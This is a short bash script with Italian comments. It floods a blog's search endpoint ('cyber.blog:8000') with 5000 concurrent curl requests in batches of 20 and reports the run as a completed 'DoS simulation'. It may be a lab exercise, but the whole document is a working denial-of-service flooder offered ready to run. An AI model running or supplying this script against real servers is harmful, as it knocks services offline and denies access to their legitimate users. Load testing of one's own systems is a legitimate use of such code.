#!/bin/bash

URL="http://cyber.blog:8000/articles/search?query="
WORD="hacked"
COUNT=5000
BATCH=20

for ((i=1; i<=COUNT; i++)); do
    curl -s "${URL}${WORD}" > /dev/null &
    
    # Ogni BATCH richieste, attendi che finiscano
    if (( i % BATCH == 0 )); then
        wait
    fi
done

wait
echo "Simulazione DoS completata: $COUNT richieste inviate."